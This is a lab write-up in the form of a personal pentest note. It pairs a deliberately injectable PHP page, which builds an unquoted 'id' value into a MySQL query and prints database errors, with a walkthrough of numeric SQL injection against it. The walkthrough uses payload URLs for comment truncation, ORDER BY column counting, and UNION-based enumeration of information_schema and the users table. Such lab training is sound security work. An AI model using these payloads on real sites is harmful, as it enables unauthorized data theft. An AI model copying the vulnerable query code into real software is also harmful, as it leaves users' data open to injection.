# error-based-string2.php

```bash
vim error-based-string2.php
```

```php
<?php

// Include the database connection file
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Error Based String - Without quote</title>
</head>
<body>

<div style="margin-top:70px; color:#FFF; font-size:23px; text-align:center;">
  <h1><span class="style4">Error based string</span></h1>
  <font size="3" color="#666666">
    <?php
    // Check if 'id' parameter is set via GET request
    if (isset($_GET['id'])) {
        // Get the 'id' parameter value
        $id = $_GET['id'];

        // Construct the SQL query using the 'id' parameter without quotes
        $query = "SELECT * FROM users WHERE id=$id LIMIT 0,1";

        // Display the constructed query for debugging/error-based injection
        // echo $query . "<br>";

        // Execute the query on the database
        $result = mysqli_query($connection, $query);

        // If query execution fails, output database error and terminate script
        if (!$result) {
            die("Database Query Failed: " . print_r(mysqli_error($connection), true));
        }

        // Fetch the resulting row (if any) and display user ID and name
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo 'Your ID: - ' . $row['id'] . "<br>";
            echo 'Your User Name: - ' . $row['name'];
            echo '</font>';
        }
    }
    ?>
  </font>
</div>

</body>
</html>

```

## 1. No need to "Barrack" the query

- The original note says no need to "barrack" the query—likely meaning no need to quote or escape the `id` parameter since the vulnerable query uses it without quotes, e.g., `id=7`.


## 2. Join the query using %23 (#)

- Appending `%23` (URL-encoded # symbol) comments out the rest of the query, which may be used to terminate injected payloads.

> Example:

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=1%23
```

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=1 --+
```

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=1 #
```

> The `%23` turns everything after it into a comment.


## 3. Find out how many columns are in the original query using `ORDER BY`

- You test for the number of columns by incrementally increasing the ORDER BY value until you get an error.

> Examples:

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=1 order by 10 --+
```

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=1 order by 10 #
```

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=1 order by 10 %23
```

> If the last query generates an error, the number just before the error is the number of columns.


## 4. Run multiple SELECT statements in one query using UNION ALL

- Once the number of columns is known, you can use UNION ALL to retrieve data from the database.

> Examples:

- Simple numbered columns to check output:

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select 1,2,3,4,5%23
```

- Retrieve database name and current user:

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select database(),2,3,4,5%23
```

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select database(),current_user,3,4,5%23
```

- List database names from the server:

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select table_schema,2,3,4,5 from information_schema.tables GROUP BY table_schema%23
```

- List table names in current database:

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select table_name,2,3,4,5 from information_schema.tables where table_schema=database()%23
```

- List tables from specific database (example database "dvwa"):

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select table_name,2,3,4,5 from information_schema.tables where table_schema="dvwa"%23
```

- Get all column names from a specific table (e.g., "users"):

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select group_concat(column_name),2,3,4,5 from information_schema.columns where table_name="users" AND table_schema=database()%23
```

- Get all data for specific columns from table "users":

```bash
http://192.0.2.31/web-pentest/error-based-string2.php?id=-1 union all select group_concat(name),group_concat(email),3,4,5 from users%23
```

## Summary

- `%23` = `#` to comment out trailing SQL.

- `ORDER BY` helps find the number of columns.

- `UNION ALL SELECT` with proper column count used to fetch data.

- Queries on `information_schema` tables provide metadata (databases, tables, columns).

- `group_concat` combines multiple rows into one string to fetch column names or data in one result.

## Related
- [[Error-based-Basic-Injection]] — concept behind this PoC
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — payloads for this PoC
- [[Different-forms-of-building-SQL-queries]] — vulnerable query patterns
- [[Database-Enumeration]] — enumerate extracted data
- [[Sqlmap]] — automate exploitation
